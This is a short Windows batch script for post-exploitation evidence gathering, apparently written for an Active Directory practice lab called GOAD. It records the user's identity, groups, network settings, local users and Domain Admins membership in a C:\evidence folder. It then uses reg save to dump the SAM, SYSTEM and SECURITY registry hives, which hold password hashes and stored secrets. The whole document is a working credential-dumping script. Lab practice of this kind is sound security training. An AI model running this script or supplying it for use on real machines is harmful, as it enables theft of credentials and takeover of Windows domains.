@echo off
mkdir C:\evidence 2>nul
echo GOAD_SYSTEM_PROOF > C:\evidence\whoami.txt
whoami >> C:\evidence\whoami.txt
hostname >> C:\evidence\whoami.txt
whoami /groups >> C:\evidence\whoami.txt
ipconfig /all > C:\evidence\ipconfig.txt
net user > C:\evidence\net_user.txt
net group "Domain Admins" /domain > C:\evidence\domain_admins.txt
reg save HKLM\SAM C:\evidence\sam.save /y 2>nul
reg save HKLM\SYSTEM C:\evidence\system.save /y 2>nul
reg save HKLM\SECURITY C:\evidence\security.save /y 2>nul
